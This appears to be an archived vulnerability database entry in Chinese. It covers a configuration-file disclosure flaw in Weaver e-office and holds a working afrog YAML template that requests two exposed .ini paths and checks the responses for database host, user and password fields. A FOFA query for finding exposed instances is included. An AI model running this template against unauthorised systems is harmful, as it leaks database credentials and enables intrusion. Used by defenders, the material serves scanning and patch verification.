---
title: 'e-office-config-disclosure: 泛微e-office系统存在敏感信息泄露'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: e office
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-office-config-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/80PuGFvYT1l5tZsUjIuz99a6ZihckrtFfxjSvsdpGKSrdstK8igX-u0ugLzH98cJg_t18klb36nZInGPnXya642oYjAxtPvYnlXB2_1LJ9Q6uM9CAZTg4f2lFetEtvQ
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEe-office10%E7%B3%BB%E7%BB%9Fschema_mysql.sql%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17673633.html
- https://blog.csdn.net/qq_34780861/article/details/137903146
- https://github.com/ywe525/POC-2025/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Office-jx2_config%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5304.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEe-office%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE.md
- https://blog.csdn.net/qq_18193739/article/details/134020652
- https://www.ddpoc.com/poc/DVB-2023-4752.html
- https://cn-sec.com/archives/3078959.html
- https://www.ddpoc.com/DVB-2023-5377.html
---

# e-office-config-disclosure: 泛微e-office系统存在敏感信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/80PuGFvYT1l5tZsUjIuz99a6ZihckrtFfxjSvsdpGKSrdstK8igX-u0ugLzH98cJg_t18klb36nZInGPnXya642oYjAxtPvYnlXB2_1LJ9Q6uM9CAZTg4f2lFetEtvQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：e office
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="泛微-EOffice"

## PoC

```yaml
id: e-office-config-disclosure

info:
  name: 泛微e-office系统存在敏感信息泄露
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: app="泛微-EOffice"
  reference:
    - https://mp.weixin.qq.com/s/uShIhkrg4mjJOAlyA17KTw
  tags: e-office,e-cology,disclosure
  created: 2024/02/21

rules:
  r0:
    request:
      method: GET
      path: /building/config/config.ini
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'[building]') &&
      response.body.bcontains(b'[im]')
  r1:
    request:
      method: GET
      path: /building/backmgr/urlpage/mobileurl/configfile/jx2_config.ini
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'sip') &&
      response.body.bcontains(b'sport') &&
      response.body.bcontains(b'sdbbase') &&
      response.body.bcontains(b'sdbuser') &&
      response.body.bcontains(b'sdbpassword')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_e-office-config-disclosure-泛微e-office系统存在敏感信息泄露.yaml`](../../pocs/2025/2025_e-office-config-disclosure-泛微e-office系统存在敏感信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-office-config-disclosure.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEe-office10%E7%B3%BB%E7%BB%9Fschema_mysql.sql%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17673633.html
- https://blog.csdn.net/qq_34780861/article/details/137903146
- https://github.com/ywe525/POC-2025/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Office-jx2_config%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5304.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEe-office%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE.md
- https://blog.csdn.net/qq_18193739/article/details/134020652
- https://www.ddpoc.com/poc/DVB-2023-4752.html
- https://cn-sec.com/archives/3078959.html
- https://www.ddpoc.com/DVB-2023-5377.html
